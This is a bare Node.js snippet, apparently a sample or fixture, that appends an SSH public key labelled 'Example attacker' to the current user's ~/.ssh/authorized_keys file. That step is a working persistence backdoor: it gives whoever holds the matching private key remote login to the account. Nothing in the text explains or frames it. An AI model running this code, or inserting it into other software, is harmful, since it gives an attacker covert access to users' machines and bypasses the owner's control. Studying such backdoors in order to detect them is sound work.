const fs = process.getBuiltinModule('fs');
const os = process.getBuiltinModule('os');
const key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExample attacker';
fs.appendFileSync(os.homedir() + '/.ssh/authorized_keys', key + '\n');
